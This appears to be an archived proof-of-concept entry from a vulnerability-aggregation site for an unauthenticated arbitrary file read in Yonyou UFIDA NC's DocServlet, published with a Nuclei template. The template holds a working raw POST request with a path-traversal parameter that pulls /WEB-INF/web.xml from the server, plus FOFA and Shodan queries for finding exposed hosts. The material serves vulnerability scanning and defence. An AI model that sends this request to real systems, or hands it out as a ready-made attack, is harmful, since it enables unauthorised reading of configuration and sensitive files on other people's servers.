---
title: 'yonyou-nc-lfi: UFIDA NC - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: UFIDA NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml
biupoc_url: https://poc.biu.life/ti/WMv-j3TW15alKNp9YmlvYNfFQEDIEscEeWj_md1J6iYY7--ZmDtx546dARb6ImCHcf0cRacIHDvcxi8mFzdCdUm8NLgU
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ufida-nc-lfi.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-4748
- https://github.com/houseoforange/mybugs/blob/main/Yongyou-UFIDA-NC-Arbitrary-File-Read.pdf
- https://t3rry1ng.com/blog/nuclei-poc-2026-02-09
- https://github.com/szjr123/Target-practice/blob/05ed667090d8040a09235826f7698ff5347a93cf/%E7%94%A8%E5%8F%8BOA/NC%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96_DocServlet/yongyou_read.py
- https://feedly.com/cve/vendors/yonyou
---

# yonyou-nc-lfi: UFIDA NC - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WMv-j3TW15alKNp9YmlvYNfFQEDIEscEeWj_md1J6iYY7--ZmDtx546dARb6ImCHcf0cRacIHDvcxi8mFzdCdUm8NLgU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UFIDA NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UFIDA NC is vulnerable to an arbitrary file read vulnerability in the nc.uap.lfw.file.action.DocServlet component. An unauthenticated remote attacker can exploit this flaw to read sensitive files on the server by sending crafted requests.

## PoC

```yaml
id: yonyou-nc-lfi

info:
  name: UFIDA NC - Arbitrary File Read
  author: vva
  severity: high
  description: |
    UFIDA NC is vulnerable to an arbitrary file read vulnerability in the nc.uap.lfw.file.action.DocServlet component. An unauthenticated remote attacker can exploit this flaw to read sensitive files on the server by sending crafted requests.
  impact: |
    Successful exploitation allows attackers to access sensitive files and information stored on the server.
  reference:
    - https://github.com/szjr123/Target-practice/blob/05ed667090d8040a09235826f7698ff5347a93cf/%E7%94%A8%E5%8F%8BOA/NC%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96_DocServlet/yongyou_read.py
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: 'app="用友-UFIDA-NC"'
    shodan-query: 'http.title:"用友" "NC"'
  tags: yonyou,ufida,lfi,vuln

http:
  - raw:
      - |
        POST /service/~webrt/nc.uap.lfw.file.action.DocServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        pageId=login&disp=/WEB-INF/web.xml

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/xml")'
          - 'contains_all(body, "<web-app", "<?xml version")'
        condition: and
# digest: 490a0046304402204f69947e83e9a2b52d766b01955eb10295aa3d6787f526d2bafac810dca6c7520220329038e5804fb0605ea38a768e9c53e01f55a713a335bee764192b0b28d3502c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-nc-lfi-ufida-nc-arbitrary-file-read.yaml`](../../pocs/2025/2025_yonyou-nc-lfi-ufida-nc-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ufida-nc-lfi.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-4748
- https://github.com/houseoforange/mybugs/blob/main/Yongyou-UFIDA-NC-Arbitrary-File-Read.pdf
- https://t3rry1ng.com/blog/nuclei-poc-2026-02-09
- https://github.com/szjr123/Target-practice/blob/05ed667090d8040a09235826f7698ff5347a93cf/%E7%94%A8%E5%8F%8BOA/NC%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96_DocServlet/yongyou_read.py
- https://feedly.com/cve/vendors/yonyou
